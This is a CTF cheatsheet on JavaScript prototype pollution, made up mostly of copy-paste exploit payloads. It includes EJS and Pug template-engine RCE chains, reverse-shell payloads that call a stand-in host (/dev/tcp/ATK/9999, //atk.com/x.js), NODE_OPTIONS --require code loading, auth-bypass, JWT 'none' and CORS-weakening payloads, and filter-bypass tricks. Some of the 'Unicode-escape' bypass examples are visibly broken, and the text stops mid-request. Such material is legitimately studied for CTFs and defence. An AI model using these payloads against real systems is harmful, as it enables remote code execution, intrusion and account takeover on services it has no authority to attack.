# Prototype Pollution — Hard CTF Web Cheatsheet

> JavaScript only. You inject one extra property into `Object.prototype` — that property silently leaks into every object in the runtime that doesn't shadow it. The vulnerability is the assignment; the *impact* comes from a downstream **gadget** that reads the polluted property and turns it into XSS / RCE / auth bypass.
> Hard CTF reality: easy = paste `{"__proto__":{"isAdmin":true}}`. Hard = `__proto__` keyword filtered + JSON-parse doesn't pollute + you must find a recursive-merge sink + chain to a gadget you've never heard of. Optimize for **finding the gadget**, not for the pollution syntax.

---

## 0. The CTF mental model (read this first)

A prototype pollution challenge has 4 walls:

1. **Sink wall** — does a JS function recursively assign user-controlled keys into a target object? (Recursive `merge`, `extend`, `set`, `defaultsDeep`, `parsePath`.) JSON.parse alone does **not** pollute — only the *merge after parse* does.
2. **Reachability wall** — can your input reach a `__proto__` / `constructor.prototype` key path? (JSON body, query string via `qs` parser, HPP, multipart, header parsing, custom deep-merge.)
3. **Gadget wall** — does any code downstream read a property from an object without setting it explicitly? (Express render-options, template engines, child_process env, mongoose options, lodash defaults.) **This is where you spend 80% of your time.**
4. **Persistence wall** — does the pollution survive across requests? (Per-request object — limited blast radius; global app object — sticks forever; sub-app context — depends on framework.)

Easy CTF = walls 1+2 trivial, gadget obvious (e.g., `isAdmin`). Hard CTF = walls 3+4 stacked with a non-public gadget you must reverse from source.

### Signals it's a prototype pollution challenge

- Stack is **Node.js** (`X-Powered-By: Express`, `Set-Cookie: connect.sid=...`, `Content-Type: application/json; charset=utf-8`, response body shape).
- App uses **`lodash`**, **`merge`**, **`defaultsDeep`**, **`extend`**, **jQuery `$.extend(true,...)`**, **deep-set/get**, **custom `merge` function**, **`Object.assign` in a loop**.
- Query string `?a[b]=c` → server processes as nested object → you can probably nest `__proto__`.
- Body parser is `body-parser` JSON or `qs`-style URL-encoded.
- App lets you submit a **JSON config / settings / metadata** blob.
- App uses **EJS / Pug / Handlebars** for templating (every one has a known gadget).
- Challenge description hints at "merge user input with defaults" / "deep clone" / "import settings".
- Front-end uses **jQuery** / **AngularJS** / **DOMpurify older** → client-side PP → DOM XSS.

### Identification — quick probes

Send these *one at a time* and check if a subsequent unrelated request returns the polluted property.

```json
{"__proto__":{"polluted":"YES"}}
{"constructor":{"prototype":{"polluted":"YES"}}}
{"__proto__.polluted":"YES"}
{"__proto__":{"toString":"x"}}   // existence check via toString override
```

Then check leakage with `GET /any-json-endpoint` — does the response contain `"polluted":"YES"` mixed in with normal fields it didn't ask for? If yes → confirmed pollution.

---

## 1. JS prototype refresher (1-minute)

```javascript
const o = {};
o.toString;                          // → [Function: toString] (inherited from Object.prototype)
o.__proto__ === Object.prototype;    // → true
Object.prototype.x = 'leak';
({}).x;                              // → 'leak'   ← every new object inherits it
```

`__proto__` is a getter/setter on `Object.prototype` itself. Setting `o.__proto__.x = 1` modifies `Object.prototype.x`. **All objects on the heap now have `.x === 1` unless they shadow.**

`constructor.prototype` is the same target via a different route:

```javascript
({}).constructor === Object;
({}).constructor.prototype === Object.prototype;
```

### 1.1 Why JSON.parse doesn't pollute (anymore)

```javascript
JSON.parse('{"__proto__":{"foo":1}}')
// → { __proto__: { foo: 1 } }    -- as a literal __proto__ key, not a setter
({}).foo                            // → undefined  (didn't pollute)
```

Modern JSON.parse treats `__proto__` as an *own* property, not the setter. **Pollution happens at the next step**: when something *assigns* the parsed object's keys onto another object, and that "something" walks keys recursively without filtering `__proto__`.

So the *bug* is in the merge function, not in JSON.parse.

### 1.2 The pollution sink — what's vulnerable

```javascript
function merge(target, source){
  for (const k in source){
    if (typeof source[k] === 'object' && source[k] !== null){
      if (!target[k]) target[k] = {};
      merge(target[k], source[k]);    // ← recursive into target[__proto__] = Object.prototype
    } else {
      target[k] = source[k];          // ← writes onto Object.prototype.foo
    }
  }
}
merge({}, JSON.parse('{"__proto__":{"isAdmin":true}}'));
({}).isAdmin   // → true  ← pollution succeeded
```

That's the pattern. Any `for (k in src) target[k] = src[k]` style recursion that walks objects without `Object.prototype.hasOwnProperty.call(src, k)` or `k === '__proto__'` checks.

---

## 2. Detection — universal probes

### 2.1 The 4-channel test

Pollution can land via 4 transport channels. Try all four against every endpoint:

| Channel             | Probe                                                                        |
|---------------------|------------------------------------------------------------------------------|
| **JSON body**       | `{"__proto__":{"polluted":"YES"}}`                                          |
| **JSON body alt**   | `{"constructor":{"prototype":{"polluted":"YES"}}}`                          |
| **Query string**    | `?__proto__[polluted]=YES`  (via qs parser)                                  |
| **Query alt**       | `?__proto__.polluted=YES`                                                    |
| **Form-encoded**    | `__proto__[polluted]=YES`                                                    |
| **Multipart field name** | `name="__proto__[polluted]"` value=`YES`                                |

Spray each. Then verify with an unrelated endpoint (see §2.3).

### 2.2 Reflection oracle (when pollution succeeds)

After polluting, the runtime now believes every object has that property. So if any endpoint returns an object that's serialized via `JSON.stringify(obj)` and `obj` doesn't shadow your prop → it leaks.

```
POST /api/profile  {"__proto__":{"polluted":"YES"}}
GET  /api/products       ← response shape now includes `"polluted":"YES"` somewhere
```

**Tricky:** `JSON.stringify(o)` does NOT iterate over inherited properties by default. So the test only fires if downstream code uses `for...in` or `Object.keys` + manual serialization, or if a templating engine walks the prototype chain.

Better oracle: pollute a known-used property:

```json
{"__proto__":{"toString":"polluted!"}}
```

Then check any response/error that ever calls `.toString()` on an object.

### 2.3 Error-based oracle

Pollute a `Symbol.toPrimitive`-adjacent property or a known internal:

```json
{"__proto__":{"length":0}}
```

If any internal array-like usage breaks (responses become empty arrays), pollution worked.

```json
{"__proto__":{"shell":"/bin/x"}}
```

If a `child_process.spawn` somewhere uses `opts.shell`, it'll try to launch `/bin/x` → error in logs → server may 500 → fingerprint.

### 2.4 Pollution-only-once detection

After polluting, the runtime stays polluted **for that process**. If the CTF uses a multi-worker cluster (`cluster`/`pm2`), only some workers carry your pollution → flaky responses. Pin the test by reusing a keep-alive connection (same worker).

### 2.5 `__proto__` keyword stripped — fallback

If `__proto__` keyword is filtered (some libs), try:

```
constructor.prototype.foo=bar
constructor[prototype][foo]=bar
__proto__.foo=bar           (single-bracket; many parsers split keys on `.`)
__proto__/foo=bar           (depending on the deep-set lib's separator)
```

---

## 3. Source patterns — recognize them in source code

Hard CTF often hands you Node source. Grep for these:

| Pattern                                    | Library             |
|--------------------------------------------|---------------------|
| `lodash.merge`, `_.merge`                  | lodash <4.17.5 vuln |
| `lodash.defaultsDeep`, `_.defaultsDeep`    | lodash <4.17.4 vuln |
| `lodash.set`, `_.set`                       | lodash <4.17.11 vuln (path-based) |
| `lodash.zipObjectDeep`, `_.zipObjectDeep`   | lodash <4.17.16     |
| `lodash.mergeWith`, `_.mergeWith`           | lodash old          |
| `$.extend(true, ...)`                       | jQuery <3.4 vuln    |
| `Object.assign` in a `for` loop             | hand-rolled merge   |
| `for (const k in src) target[k] = src[k]`   | hand-rolled         |
| `Object.keys(src).forEach(...)`             | hand-rolled         |
| `merge(target, source)` (any def)           | hand-rolled         |
| `deepmerge`, `deep-extend`, `extend` npm    | many vulnerable in older versions |
| `dot-prop set`, `lodash get/set`            | path-based pollution|
| `qs.parse(...)` w/ deep                     | qs <6.7.x — `?__proto__[x]=y` works |
| `body-parser.urlencoded({extended:true})`   | uses qs            |
| `mquery.merge`                              | mongoose internal  |
| `Reflect.set` walking on `__proto__`         | edge case          |
| `set-value`, `unset-value`                  | very vulnerable in older versions |
| `mixin-deep`                                 | vuln              |
| `merge-options`                              | varies            |
| `pino` deep-extend                           | varies            |
| `js-yaml.load`                               | YAML allows `__proto__` keys → pollutes when merged |

### 3.1 Custom sink — code review

Look for any function that takes (target, source) and recursively assigns. Even if it uses `_.isObject(src[k])` check, if it doesn't filter `__proto__` / `constructor` it's vulnerable.

```javascript
// VULN
function deepSet(obj, path, value){
  const parts = path.split('.');
  let cur = obj;
  for (let i=0; i<parts.length-1; i++){
    if (!cur[parts[i]]) cur[parts[i]] = {};
    cur = cur[parts[i]];          // ← cur = obj.__proto__ = Object.prototype
  }
  cur[parts[parts.length-1]] = value;
}
deepSet({}, '__proto__.polluted', 'YES');
({}).polluted;   // → 'YES'
```

---

## 4. Pollution syntax — every variant

Different sinks decode the path differently. Try every form.

### 4.1 JSON body

```json
{"__proto__":{"foo":"bar"}}                              // most common
{"constructor":{"prototype":{"foo":"bar"}}}              // when __proto__ blocked
{"__proto__":{"toString":{"foo":"bar"}}}                 // override toString to return obj
{"__proto__":{"constructor":{"prototype":{"foo":"bar"}}}}// nested for picky filters
{"a":{"__proto__":{"foo":"bar"}}}                        // pollution from nested
{"a":{"b":{"__proto__":{"foo":"bar"}}}}                  // deeper
{"__proto__": null}                                       // sanity check — should error or empty
```

### 4.2 Path-style (dot-notation sinks)

```
__proto__.polluted=YES
constructor.prototype.polluted=YES
a.__proto__.polluted=YES
[__proto__][polluted]=YES
```

When path-walk lib splits on `.` or `[`, both styles work.

### 4.3 Query string (`qs` parser, `body-parser` extended)

```
?__proto__[polluted]=YES
?__proto__.polluted=YES
?constructor[prototype][polluted]=YES
?a[__proto__][polluted]=YES
?__proto__[]=YES                                # array form, less useful
?a[__proto__][toString]=overridden
```

The `qs` library expands `?a[b][c]=1` into `{a:{b:{c:'1'}}}` — making `__proto__` reachable through query.

### 4.4 Form-encoded body

```
__proto__[polluted]=YES
__proto__.polluted=YES
```

Same as query — same parser.

### 4.5 YAML

```yaml
__proto__:
  polluted: YES

constructor:
  prototype:
    polluted: YES
```

YAML doesn't strip `__proto__` — when subsequently merged → pollution.

### 4.6 Multipart form field

```
Content-Disposition: form-data; name="__proto__[polluted]"

YES
```

### 4.7 Headers / cookies (rare but real)

Some apps deep-merge headers/cookies into an options object:

```
Cookie: __proto__.polluted=YES; session=...
X-Custom: __proto__[polluted]=YES
```

### 4.8 Nesting tricks for filter bypass

```json
{"___proto__":{"foo":"bar"}}        # unicode-escaped __proto__
{"_proto_":{"foo":"bar"}}                                # single underscore — usually wrong, but worth trying
{"\\u005f\\u005fproto\\u005f\\u005f":{"x":1}}            # double-escape
```

Most filters use `=== '__proto__'` string match — Unicode escapes survive JSON.parse but the string identity check still matches. The trick works only when the filter applies to the *body string* (regex) not parsed-key.

---

## 5. Gadgets — converting pollution into impact

A "gadget" is a place in the codebase (yours or a library's) where code reads `someObject.prop` without setting it, allowing the polluted value to be used. Below are the most-paying gadgets per Node ecosystem.

### 5.1 Express + EJS — the canonical RCE gadget ⭐⭐⭐

Express stores rendering options on `res.locals` and `app.locals`. EJS calls into them with the `settings['view options']` object.

EJS has a `outputFunctionName` option. When set, EJS *prepends* it to the compiled template function body, then `eval`s. Inject:

```json
{"__proto__":{"outputFunctionName":"x;return process.mainModule.require('child_process').execSync('id').toString();var __tmp1"}}
```

Then trigger any `res.render('view')` — the compiled function becomes:

```js
function anonymous(...) {
  var __output = "";
  x;return process.mainModule.require('child_process').execSync('id').toString();var __tmp1 = function(s){...};
  ...
}
```

→ RCE on next render.

Variants:

```json
{"__proto__":{"client":"true","escapeFunction":"1; return process.mainModule.require('child_process').execSync('id').toString()"}}

{"__proto__":{"escapeFunction":"return process.mainModule.require('child_process').execSync('id').toString()"}}
```

The `escapeFunction` is `eval`'d into the compiled template.

### 5.2 Express + Pug — RCE gadget ⭐⭐

Pug has a `pretty` option and a `compileDebug` option. Pollute:

```json
{"__proto__":{"pretty":"x; process.mainModule.require('child_process').execSync('id'); //","compileDebug":true}}
```

Pug's `pretty` value lands inside generated code as a string literal — escape it.

Better gadget — Pug's `block` headers via `head`:

```json
{"__proto__":{"head":"/*1*/);process.mainModule.require('child_process').execSync('touch /tmp/pwn');/*"}}
```

This injects into Pug's compiled JS prelude.

### 5.3 Handlebars — RCE gadget ⭐⭐

Handlebars compiles templates to JS. If app uses `Handlebars.compile(tpl)` and one of `Handlebars` global options is polluted:

```json
{"__proto__":{"type":"Program","body":[{"type":"MustacheStatement","path":{"type":"PathExpression","data":false,"depth":0,"parts":["constructor","constructor","return process.mainModule.require('child_process').execSync('id').toString();"],"original":"constructor.constructor","loc":{}},"params":[],"hash":{},"escaped":true,"strict":true,"loc":{}}],"openStrip":{},"inverseStrip":{},"closeStrip":{},"loc":{}}}
```

(Complex; see PortSwigger Web Security Academy lab for canonical form.)

### 5.4 jQuery `$.extend(true, ...)` → DOM XSS ⭐⭐

jQuery <3.4.0 — `$.extend(true, {}, JSON.parse(userInput))` pollutes. Then any subsequent `$('<div>', {options})` reads polluted prop → may execute.

Classic gadget:

```json
{"__proto__":{"hasOwnProperty":false}}
```

Breaks jQuery internal `hasOwnProperty` check → enables further injection.

### 5.5 AngularJS — `$digest` PP ⭐

AngularJS templates evaluate expressions; pollution of `Object.prototype` may enable SSTI-style escape from sandbox.

### 5.6 `child_process` — Env / shell / options gadget ⭐⭐⭐

`child_process.spawn(cmd, args, options)` — if any option is polluted via `Object.prototype`, it applies to every spawn call.

```json
{"__proto__":{"shell":"node","env":{"NODE_OPTIONS":"--inspect-brk=0.0.0.0:9999"}}}
{"__proto__":{"shell":"/bin/bash"}}
{"__proto__":{"argv0":"/bin/bash -c 'bash -i >& /dev/tcp/atk/9999 0>&1'"}}
```

Now any `exec('ls')` runs `bash -c ls` with your env — or, with `NODE_OPTIONS`, opens a debug port → RCE via debugger.

### 5.7 `NODE_OPTIONS` env injection (the gold RCE) ⭐⭐⭐

```json
{"__proto__":{"env":{"NODE_OPTIONS":"--require=/proc/self/cwd/uploaded.js"}}}
```

If any child Node process is spawned after pollution → `NODE_OPTIONS` loads your uploaded JS → RCE.

Also:

```
NODE_OPTIONS="--require /tmp/payload.js"
NODE_V8_COVERAGE=<path>           # writes V8 coverage to a path you control
```

### 5.8 Mongoose / MongoDB ⭐

Mongoose treats `__proto__` differently — but query operators like `$where`, `$function` may run if pollution enables `useUnifiedTopology` quirks. Less direct than EJS gadget.

### 5.9 `body-parser` / Express defaults

`{type: undefined}` polluted → fallback content-type → parser confusion.

### 5.10 Mongoose `.find()` `select`

Pollute:

```json
{"__proto__":{"+password":1}}
```

If the Mongoose select string is built from concatenation, you might force-include a normally-hidden field.

### 5.11 ESLint config / loader

Server-side build/load processes that read config via `defaultsDeep` from user input can be polluted into running a malicious loader on next build.

### 5.12 `passport` / authentication

```json
{"__proto__":{"user":{"id":1,"isAdmin":true}}}
```

If a downstream middleware reads `req.user?.isAdmin` and `req.user` is `{}` (no user), pollution provides the inherited `isAdmin: true` → admin bypass.

### 5.13 Express render — `view options`

```json
{"__proto__":{"view options":{"escapeFunction":"return process.mainModule.require('child_process').execSync('id').toString()"}}}
```

Or shorter chain via just `outputFunctionName`/`escapeFunction` (§5.1).

### 5.14 Custom app gadgets

For each request/response, look at `for (k in obj)` loops in business logic. Anything that *reads* an object's property by name is a candidate gadget.

---

## 6. Client-side prototype pollution (DOM-side) ⭐⭐

Same vulnerability class, but in the browser. Pollution comes from URL/query/hash and lands via `location.search` → libs like jQuery, AngularJS, lodash.

### 6.1 Sources (in browser)

- `location.search`, `location.hash` parsed by `URLSearchParams` + custom deep-set.
- `window.postMessage` receivers that merge into config.
- `JSON.parse(document.cookie)` + merge.
- `localStorage.getItem(...)` parsed + merged.

### 6.2 Sinks → DOM XSS

The most common chain: pollute `Object.prototype.src`, `Object.prototype.innerHTML`, then a template lib that builds DOM via options object → reads inherited `src`/`innerHTML` → XSS.

```javascript
// Vulnerable code:
function setEl(el, opts){
  if (opts.src) el.src = opts.src;
  if (opts.innerHTML) el.innerHTML = opts.innerHTML;   // ← XSS
}
setEl(document.createElement('img'), {});   // ← {} has polluted innerHTML
```

Polluted via URL:

```
https://target.com/#__proto__[innerHTML]=<img%20src=x%20onerror=alert(1)>
```

### 6.3 Common client-side libraries with PP bugs (CVE history)

- **jQuery** <3.4.0 — `$.extend(true,...)`.
- **AngularJS** <1.8 — `$controllerProvider` pollution via `$digest`.
- **DOMPurify** <2.0.x — config pollution.
- **lodash** browser bundle.
- **jQuery UI** widget.merge.
- **Highcharts** — pollution → XSS via chart options.
- **Knockout.js** — older versions.

### 6.4 Client-side detection

Open dev tools console after visiting URL:

```javascript
({}).polluted   // → 'YES' if pollution succeeded
```

### 6.5 Tools

- **ppfinder** (Chrome ext) — finds client-side PP gadgets.
- **PPScan** — Burp extension.
- **PortSwigger DOM Invader** — built-in PP detection.

---

## 7. Path-based pollution (`set-value`, `lodash.set`)

`lodash.set(obj, 'a.b.c', 1)` walks the path. If path is user-controlled:

```javascript
_.set({}, userPath, userValue);
```

```
userPath = "__proto__.polluted"
userPath = "constructor.prototype.polluted"
userPath = "a.__proto__.polluted"
```

→ pollution.

In real apps, this shows up as "set a key on user config":

```
POST /api/config
{"key":"__proto__.foo","value":"bar"}
```

---

## 8. YAML / TOML / XML prototype pollution

### 8.1 YAML

`js-yaml.load(userYaml)` returns an object. If the YAML has `__proto__:`, the key is parsed literally. Then merge → pollution.

```yaml
__proto__:
  isAdmin: true
```

Pair with any merge sink — same chain.

### 8.2 TOML

`@iarna/toml` parsing of:

```toml
[__proto__]
isAdmin = true
```

Same idea.

### 8.3 XML → JS conversion

`xml2js` produces nested objects from XML. Crafted XML with `__proto__` element name flows into merge → pollution.

```xml
<root>
  <__proto__><isAdmin>true</isAdmin></__proto__>
</root>
```

(Surface for CTF when app accepts XML alongside JSON.)

---

## 9. Filter bypass arsenal

### 9.1 When `__proto__` is filtered (regex / sanitizer)

```json
{"constructor":{"prototype":{"foo":"bar"}}}     // most common bypass
```

When *both* `__proto__` and `constructor.prototype` are filtered:

```json
{"__pro__proto__to__":{"foo":1}}      // if filter replaces with empty, becomes __proto__
{"a":{"__proto__":{"foo":1}}}          // nested may slip
```

### 9.2 Unicode-escape `__proto__`

```json
{"__proto__":{"foo":1}}
```

JSON.parse decodes to `__proto__`. If sanitizer regex'd the *raw body string*, it missed the escape; parser produces the dangerous key.

### 9.3 Mixed-case / non-`__proto__` aliases

JS only honours `__proto__` exactly — no case variants. So `__PROTO__` won't pollute. But `constructor.prototype` is the universal alias.

### 9.4 Splitting via custom separators

`lodash.set(o, path)` uses `.` as separator. Use `'a.__proto__.x'`. But `dot-prop` may use `\\.` for escapes. Try variations:

```
a.__proto__.x
a/__proto__/x
a[__proto__][x]
a__proto__.x          (if separator is custom)
```

### 9.5 Custom hasOwn-only filter

```javascript
function safeMerge(t, s){
  for (const k in s) if (Object.prototype.hasOwnProperty.call(s, k)){
    ...
  }
}
```

This blocks `__proto__` via inheritance check — BUT if you control the *parsed JSON object*, `__proto__` is an *own* property in modern JSON.parse (it's set as a literal key when received in JSON). So `hasOwnProperty` doesn't save you when the source comes from `JSON.parse`.

`Object.create(null)` for the target *does* save (no `__proto__` setter at all).

---

## 10. Persistence + blast radius

### 10.1 Global pollution

Once `Object.prototype.x = ...` is set, **every object** in that Node process sees it until process restart. CTF advantage: pollute once, exploit any subsequent endpoint.

### 10.2 Cluster / PM2

Multi-worker setups: each worker is a separate process with its own `Object.prototype`. You need to hit *the same worker* twice. Use keep-alive + sticky-cookie / consistent connection.

```bash
curl --resolve target.com:443:<ip> -H 'Connection: keep-alive' ...
```

### 10.3 Reset on process restart

A long-lived CTF infra restarts Node periodically (PM2 watchdog). Pollution doesn't persist past restart.

### 10.4 Per-request

If pollution happens via `merge(req.body, defaults)` where defaults is a fresh object each request — no carry-over. You need to trigger the gadget in the same request flow.

---

## 11. Chain to RCE — practical recipes

### 11.1 Express + EJS RCE — full chain

1. Confirm Express + EJS via headers + `view engine`.
2. Find an endpoint that does `res.render(...)` after a merge.
3. POST `{"__proto__":{"outputFunctionName":"x;global.process.mainModule.require('child_process').execSync('id');var y"}}`.
4. Trigger render endpoint → RCE.

### 11.2 Express + Pug RCE

1. Confirm Pug.
2. POST `{"__proto__":{"compileDebug":true,"self":true,"line":"console.log(global.process.mainModule.require('child_process').execSync('id').toString())"}}`.
3. Trigger render → RCE.

### 11.3 Generic `child_process` env

1. Pollute `Object.prototype.env.NODE_OPTIONS = "--require /tmp/x.js"`.
2. Upload `/tmp/x.js` (via file upload).
3. Trigger any Node subprocess (image-convert, PDF gen, git, etc.) → loads your JS.

### 11.4 Cluster-wide pollution

If app spawns workers via `cluster.fork()` with `env` passed in, polluted `env` propagates to ALL future workers. Persistence across restarts in some setups.

---

## 12. Recent hard-CTF Prototype Pollution archetypes (2023–2026)

What "hard PP" looks like in modern HTB / DiceCTF / SekaiCTF / N1CTF / 0CTF / Real-World CTF events:

1. **Express + EJS `outputFunctionName` RCE** via JSON body merge with vulnerable lodash version.
2. **Express + Pug `compileDebug`/`head` RCE** when EJS unavailable.
3. **Query-string PP via `qs` parser** (`?__proto__[foo]=bar`) + downstream gadget.
4. **Mongoose `select` pollution** to leak password fields in queries.
5. **YAML config loader** (`js-yaml.load`) merging user-supplied YAML into app config → pollution.
6. **GraphQL input deep-merge** — Apollo `merge` of user input + defaults → pollution → chain to template engine.
7. **NODE_OPTIONS env pollution** via `child_process` gadget + file-upload + git/image converter spawn.
8. **Mass-assignment style PP**: `Object.assign({}, defaults, req.body)` shouldn't pollute, but the *next* `merge(target, settings)` does.
9. **Two-stage pollution**: stage 1 pollutes `Object.prototype.toString`; stage 2 triggers `Express` log line that invokes toString on user-supplied object → arbitrary code in toString fires.
10. **Client-side DOM XSS via location.hash deep-merge** — jQuery or hand-rolled lib in admin SPA.
11. **DOMPurify config pollution** — pollute `ALLOWED_TAGS` to include `<script>`.
12. **Express render proxy** — admin clicks attacker URL → polluted via query → admin's session does the RCE.
13. **Cluster-stickying via Set-Cookie** — must pollute and exploit on same worker.
14. **`constructor.prototype` bypass** of `__proto__` regex filter.
15. **JSON5 / yaml / xml import → pollution** — alternate formats route to same merge.
16. **`set-value` path-based PP** — POST `{"path":"__proto__.x","value":"y"}`.
17. **PP → SSTI** — polluting template engine globals turns a "safe" template into SSTI gadget.
18. **PP → SSRF** — pollute fetch/axios defaults `baseURL` or `proxy` → next outbound request goes to attacker.
19. **PP → CORS bypass** — pollute `Access-Control-Allow-Origin` defaults.
20. **PP → JWT auth bypass** — pollute JWT-verifier default options (`algorithms: ['none']`).
21. **PP + GraphQL Federation** — pollution survives across subgraph boundary in shared process.
22. **PP via WebSocket message merge** — `connection_init` payload merged into session.
23. **PP via Multer/file-upload field names** — `name="__proto__[isAdmin]"`.
24. **PP via Headers merge in axios/got/node-fetch** wrapper.
25. **Persistent PP** via worker pre-warm — pollute one slow endpoint, exploit later.

---

## 13. Tools

| Tool                       | Use                                                            |
|----------------------------|----------------------------------------------------------------|
| **PPScan** (Burp ext)      | Detect PP via injection probes.                                |
| **ppfinder** (Chrome ext)  | Client-side gadget finder.                                     |
| **PortSwigger DOM Invader**| Built-in client-side PP detection.                             |
| **ppmap**                  | Automated PP exploitation tool.                                |
| **Node Inspector**         | If you get `NODE_OPTIONS=--inspect`, connect to remote debugger.|
| **`server-side-prototype-pollution`** Burp ext | Server-side detection.                       |
| **Burp Repeater**          | Manual probe-verify-pollute-exploit loop.                      |
| **`npm-vulnerable-packages` list** | Map of vulnerable libs + versions.                     |
| **CodeQL / Semgrep**       | Static analysis on Node source — finds `merge` sinks.          |
| **PayloadsAllTheThings/Prototype Pollution** | Reference.                                  |
| **HackTricks /pentesting-web/deserialization/nodejs-proto-prototype-pollution** | Reference. |
| **PortSwigger Web Security Academy — Prototype Pollution labs** | 8 labs covering client + server.       |

### 13.1 Quick PPScan-style payload set

Copy these into Burp Intruder → fire at every JSON endpoint → look for `polluted` leak:

```
{"__proto__":{"polluted":"1"}}
{"constructor":{"prototype":{"polluted":"1"}}}
{"__proto__":{"toString":"polluted"}}
{"__proto__":{"outputFunctionName":"x;throw 'POLLUTED';//"}}
{"__proto__":{"shell":"/bin/nope"}}
{"__proto__":{"polluted":1,"__proto__":{"polluted":1}}}
{"x":{"__proto__":{"polluted":"1"}}}
{"__proto__.polluted":"1"}
```

---

## 14. Decision tree (top-down per challenge)

```
Node.js confirmed?
├─ NO  → not prototype pollution (PP is JS-only)
└─ YES → look for JSON / form-body / query-string sinks
         ↓
         Try §2.1 4-channel detection
         Pollution lands? (verify via §2.2 oracle)
         ├─ NO  → look for path-based set (lodash.set), YAML loader, custom merge
         │        Check filter: __proto__ regex? → use constructor.prototype
         │        Check parser: JSON only? try qs/HPP/multipart
         │        Check sanitizer: __pro__proto__to__ recursive-strip bypass
         └─ YES → identify the gadget
                  ↓
                  Source available? → grep for `merge`, `defaultsDeep`, `set`, `extend`, EJS/Pug/Handlebars
                  Source not available? → throw known gadgets:
                    1. Express + EJS outputFunctionName / escapeFunction
                    2. Express + Pug compileDebug / head
                    3. child_process shell/env
                    4. NODE_OPTIONS --require
                    5. isAdmin / role bypass
                    6. CSP / CORS option pollution
                    7. JWT verify algorithms pollution
                  ↓
                  Trigger render/spawn/auth check → exploit fires
                  Confirm: RCE → reverse shell, file read, flag
                  No RCE? → look for auth-bypass gadget (isAdmin field)
                  Persistent? cluster-sticky? → keep-alive same worker
```

---

## 15. Defense → bypass quick map

| Defense                                            | Bypass                                                   |
|----------------------------------------------------|----------------------------------------------------------|
| `Object.create(null)` target (no proto)            | Can't pollute that object; pivot to a different sink     |
| `Object.freeze(Object.prototype)`                  | Hard stop — try other prototype chains (Array, Function) |
| Library upgraded                                    | Pivot to a different sink in same app                    |
| `__proto__` regex strip                            | `constructor.prototype`, Unicode escape, nested forms    |
| JSON.parse reviver that rejects `__proto__`        | qs/form/yaml/multipart routes that bypass JSON parser    |
| Custom `safeMerge` with `hasOwn`                   | Modern JSON.parse → `__proto__` is `own`. Still vulnerable. |
| `Map` instead of `{}`                              | Maps not poolluted by `Object.prototype`. Find non-Map sinks. |
| Sandbox / vm context                                | Pollution inside vm doesn't escape. But unsanitized argv may. |
| `JSON.stringify` w/ replacer                       | Doesn't affect pollution; affects readout. Use different oracle. |
| Cluster workers                                     | Sticky-session to one worker.                            |
| Process restart                                     | Re-pollute each session.                                  |

---

## 16. Payload library (copy-paste, organized by goal)

### 16.1 Detection (universal)

```json
{"__proto__":{"polluted":"YES"}}
{"constructor":{"prototype":{"polluted":"YES"}}}
{"__proto__":{"toString":"YES"}}
{"__proto__":{"length":0}}
```

Then probe `GET /api/anything-that-returns-json`.

### 16.2 Auth bypass — isAdmin

```json
{"__proto__":{"isAdmin":true,"role":"admin","admin":true,"is_admin":true,"superadmin":true,"verified":true,"permissions":["*"]}}
```

Then any check like `if (user.isAdmin) ...` passes for any user object that doesn't explicitly set it.

### 16.3 Express + EJS RCE

```json
{"__proto__":{"outputFunctionName":"x;global.process.mainModule.require('child_process').execSync('id > /tmp/o');var __tmp1"}}
```

Trigger by hitting any `res.render('view')` endpoint. Then read `/tmp/o` or reverse shell.

### 16.4 Express + EJS RCE (alternate)

```json
{"__proto__":{"client":true,"escapeFunction":"1; return global.process.mainModule.require('child_process').execSync('id').toString()"}}
```

### 16.5 Express + Pug RCE

```json
{"__proto__":{"compileDebug":true,"self":true,"line":"\");process.mainModule.require('child_process').execSync('touch /tmp/pwn');//"}}
```

Or via `head`:

```json
{"__proto__":{"head":"/*1*/);process.mainModule.require('child_process').execSync('id');/*"}}
```

### 16.6 Reverse shell via EJS

```json
{"__proto__":{"outputFunctionName":"x;global.process.mainModule.require('child_process').exec('bash -c \"bash -i >& /dev/tcp/ATK/9999 0>&1\"');var __tmp1"}}
```

### 16.7 Reverse shell via NODE_OPTIONS

Step 1 — upload `/tmp/r.js`:

```javascript
require('child_process').exec('bash -c "bash -i >& /dev/tcp/ATK/9999 0>&1"');
```

Step 2 — pollute:

```json
{"__proto__":{"env":{"NODE_OPTIONS":"--require=/tmp/r.js"}}}
```

Step 3 — trigger any Node `child_process` spawn (image-convert / PDF / git).

### 16.8 Query-string PP (qs)

```
?__proto__[polluted]=YES
?__proto__[outputFunctionName]=x;global.process.mainModule.require('child_process').execSync('id');var y
?__proto__[isAdmin]=true
?__proto__[shell]=/bin/bash
?__proto__[env][NODE_OPTIONS]=--require=/tmp/r.js
```

### 16.9 lodash.set path-based

```json
{"path":"__proto__.polluted","value":"YES"}
{"path":"constructor.prototype.polluted","value":"YES"}
{"path":"a.__proto__.polluted","value":"YES"}
```

### 16.10 jQuery extend XSS (client-side)

URL:

```
https://target.com/#__proto__[innerHTML]=<img src=x onerror=alert(document.domain)>
```

```
https://target.com/?__proto__[src]=//atk.com/x.js
```

### 16.11 JWT verify pollution

```json
{"__proto__":{"algorithms":["none"]}}
```

If the verifier reads `options.algorithms` and you've polluted, `none` algo passes → forged JWT accepted.

### 16.12 CORS pollution

```json
{"__proto__":{"origin":"*","credentials":true,"methods":["*"],"allowedHeaders":["*"]}}
```

### 16.13 CSP pollution (rare)

```json
{"__proto__":{"directives":{"defaultSrc":["*","'unsafe-inline'"]}}}
```

### 16.14 Mongoose select pollution

```json
{"__proto__":{"+password":1,"+secret":1,"+token":1}}
```

If app builds Mongoose select string from a default object → these fields included in next query response.

### 16.15 Filter bypass — Unicode escape

```json
{"__proto__":{"polluted":"YES"}}
```

### 16.16 Filter bypass — recursive strip

If filter does `body.replace(/__proto__/g, '')`:

```json
{"__pro__proto__to__":{"polluted":"YES"}}
```

After strip → `{"__proto__":{"polluted":"YES"}}`.

### 16.17 Combined PP + SSTI

After polluting `outputFunctionName`, send a request that renders any template — even an error 404 page that uses `res.render('404')` will fire.

### 16.18 Detection script (Node target)

```python
import requests
PROBE = {"__proto__":{"polluted":"YES-FROM-CTF"}}
sess = requests.Session()
sess.post(URL, json=PROBE)
for endpoint in ['/api/users','/api/products','/api/me','/api/config']:
  r = sess.get(BASE+endpoint)
  if 'YES-FROM-CTF' in r.text:
    print(f'POLLUTION CONFIRMED via {endpoint}')
```

### 16.19 EJS RCE one-shot (copy-paste working)

```http
POST /api/whatever-merges HTTP/1.1
Host: target.com
Content-Type: application/json
Content-Length: NNN

